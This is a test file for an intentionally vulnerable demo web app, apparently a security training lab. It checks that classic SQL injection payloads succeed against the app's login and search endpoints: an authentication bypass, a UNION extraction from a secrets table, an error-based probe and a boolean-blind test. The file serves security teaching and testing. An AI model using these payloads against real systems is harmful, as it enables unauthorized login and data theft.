"""In vulnerable mode, the classic payloads work."""

BYPASS = {"username": "' OR '1'='1' --", "password": "x"}
UNION = "' UNION SELECT id, name, value FROM secrets -- "


def test_auth_bypass_logs_in(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.post("/api/login", data=BYPASS)
    assert r.status_code == 200, r.data
    assert r.get_json()["user"]["username"] == "alice"


def test_union_extracts_secret(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.get("/api/search", query_string={"q": UNION})
    assert r.status_code == 200, r.data
    body = r.get_json()
    # The UNION payload maps (id, name, value) into the transaction columns.
    descriptions = [row["description"] for row in body["rows"]]
    assert "DV{demo_secret_value}" in descriptions


def test_error_based_leaks_schema(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.get("/api/search", query_string={"q": "'"})
    assert r.status_code == 500
    assert "Database error" in r.get_json()["error"]


def test_boolean_blind_changes_page(vulnerable_app):
    c = vulnerable_app.test_client()
    t = c.get("/api/search", query_string={"q": "x' OR '1'='1"}).get_json()["rows"]
    f = c.get("/api/search", query_string={"q": "x' OR '1'='2"}).get_json()["rows"]
    assert len(t) > len(f)